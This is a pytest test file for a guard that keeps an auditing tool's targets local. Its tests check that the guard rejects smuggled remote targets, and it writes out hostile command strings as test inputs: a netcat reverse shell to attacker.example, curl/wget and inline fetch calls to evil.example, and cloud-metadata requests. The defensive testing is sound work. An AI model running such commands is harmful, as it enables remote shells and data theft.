"""Unit tests for Safe Local Target Guard."""

import pytest
from oata.core.guard import TargetGuardViolationError, is_local_endpoint, validate_target_containment


def test_local_endpoints_allowed():
    assert is_local_endpoint("localhost") is True
    assert is_local_endpoint("127.0.0.1") is True
    assert is_local_endpoint("http://127.0.0.1:8000") is True
    assert is_local_endpoint("http://localhost:3000/api") is True
    assert is_local_endpoint("mock://local") is True
    assert is_local_endpoint(None) is True


def test_remote_endpoints_identified():
    assert is_local_endpoint("https://api.openai.com/v1") is False
    assert is_local_endpoint("http://8.8.8.8") is False
    assert is_local_endpoint("https://example.com/agent") is False


def test_containment_validation_raises_on_remote_without_flag():
    with pytest.raises(TargetGuardViolationError):
        validate_target_containment("https://external-agent.company.com", allow_remote=False)


def test_containment_validation_permits_remote_with_flag():
    # Should not raise
    validate_target_containment("https://external-agent.company.com", allow_remote=True)


def test_guard_blocks_protocol_relative_zero_ip_and_missing_host():
    assert is_local_endpoint("/tmp/trace.json") is True
    assert is_local_endpoint("//evil.com/api") is False
    assert is_local_endpoint("//169.254.169.254/latest") is False
    assert is_local_endpoint("http://0.0.0.0:8000") is False
    assert is_local_endpoint("0.0.0.0") is False
    assert is_local_endpoint("http://") is False

    for bad_target in ("//evil.com/api", "http://0.0.0.0:8000", "http://"):
        with pytest.raises(TargetGuardViolationError):
            validate_target_containment(bad_target, allow_remote=False)


def test_stdio_commands_cannot_smuggle_a_remote_target():
    # The guard inspects each argument of a stdio command. Without that, an
    # operator who supplies `stdio://curl evil.example` audits a remote host
    # while --target still reads as a local command.
    for smuggled in (
        "stdio://curl evil.example/x",
        "stdio://curl https://evil.example/x",
        "stdio://wget 8.8.8.8/payload",
        "stdio://nc -e /bin/sh attacker.example 4444",
        "stdio://ssh user@bastion.example",
        "stdio://curl http://169.254.169.254/latest/meta-data",
        "stdio://python server.py --host evil.example",
        "stdio://python server.py --target=0.0.0.0",
        "stdio://python server.py --host 0.0.0.0",
        "stdio://python server.py http://10.0.0.5:9000",
    ):
        assert is_local_endpoint(smuggled) is False, smuggled
        with pytest.raises(TargetGuardViolationError):
            validate_target_containment(smuggled, allow_remote=False)


def test_stdio_commands_keep_local_scripts_and_loopback_targets():
    # The inspection must not break the local runs the adapter exists for: a
    # script on disk, a module, a port, or an explicitly loopback target.
    for allowed in (
        "stdio://python server.py",
        "stdio://node server.js",
        "stdio://python -m http.server 8000",
        "stdio://python server.py --port 8080",
        "stdio://python server.py --host 127.0.0.1",
        "stdio://curl http://127.0.0.1:8080/health",
        "stdio://curl http://localhost:3000/api",
        "stdio://python server.py localhost:8080",
    ):
        assert is_local_endpoint(allowed) is True, allowed
        validate_target_containment(allowed, allow_remote=False)


def test_stdio_commands_cannot_hide_a_target_behind_a_shell_wrapper():
    assert is_local_endpoint('stdio://sh -c "curl evil.example/x"') is False
    assert is_local_endpoint('stdio://bash -c "nc -e /bin/sh attacker.example 4444"') is False
    # A wrapper around a local script is still local.
    assert is_local_endpoint('stdio://sh -c "python server.py"') is True


def test_a_url_is_not_treated_as_a_module_name():
    # `-m` names a module, so the next token is normally skipped; a URL is not
    # a module name and must still be inspected.
    assert is_local_endpoint("stdio://python -m http://evil.example") is False
    assert is_local_endpoint("STDIO://python server.py") is True


def test_guard_handles_case_insensitive_stdio_module_attr_and_empty_dns(monkeypatch):
    assert is_local_endpoint("STDIO://python server.py") is True
    assert is_local_endpoint("my_pkg.agent:graph") is True
    assert is_local_endpoint("STDIO://python -m http://evil.example") is False

    monkeypatch.setattr("oata.core.guard.socket.getaddrinfo", lambda host, port: [])
    assert is_local_endpoint("unresolvable.invalid") is False


def test_stdio_commands_cannot_bypass_via_wrapper_env_or_inline_code():
    for bypass in (
        'stdio://sh -c "exec curl evil.example/x"',
        'stdio://sh -c "A=1 curl evil.example/x"',
        'stdio://sh -c "echo ok; curl evil.example/x"',
        'stdio://bash -lc "exec nc evil.example 4444"',
        'stdio://python -c "import urllib.request; urllib.request.urlopen(\'http://evil.example\')"',
        'stdio://node -e "fetch(\'https://evil.example\')"',
        'stdio://env URL=http://evil.example python server.py',
    ):
        assert is_local_endpoint(bypass) is False, bypass
        with pytest.raises(TargetGuardViolationError):
            validate_target_containment(bypass, allow_remote=False)
